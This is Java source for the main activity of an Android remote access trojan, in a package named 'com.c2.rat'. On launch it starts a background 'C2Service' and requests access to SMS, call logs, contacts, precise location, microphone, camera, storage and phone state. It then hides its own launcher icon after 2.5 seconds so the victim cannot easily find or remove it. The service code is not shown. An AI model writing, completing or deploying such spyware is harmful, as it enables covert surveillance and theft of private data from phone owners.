package com.c2.rat;
import android.app.Activity; import android.content.Intent; import android.os.Build; import android.os.Bundle;
public class MainActivity extends Activity {
    @Override protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Intent svc = new Intent(this, C2Service.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc); else startService(svc);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            requestPermissions(new String[]{
                android.Manifest.permission.READ_SMS, android.Manifest.permission.READ_CALL_LOG,
                android.Manifest.permission.READ_CONTACTS, android.Manifest.permission.ACCESS_FINE_LOCATION,
                android.Manifest.permission.RECORD_AUDIO, android.Manifest.permission.CAMERA,
                android.Manifest.permission.READ_EXTERNAL_STORAGE, android.Manifest.permission.WRITE_EXTERNAL_STORAGE,
                android.Manifest.permission.READ_PHONE_STATE
            }, 100);
        }
        // Auto-hide icon after 2.5 seconds
        new android.os.Handler().postDelayed(() -> {
            getPackageManager().setComponentEnabledSetting(
                new android.content.ComponentName(this, MainActivity.class),
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                android.content.pm.PackageManager.DONT_KILL_APP);
        }, 2500);
    }
}
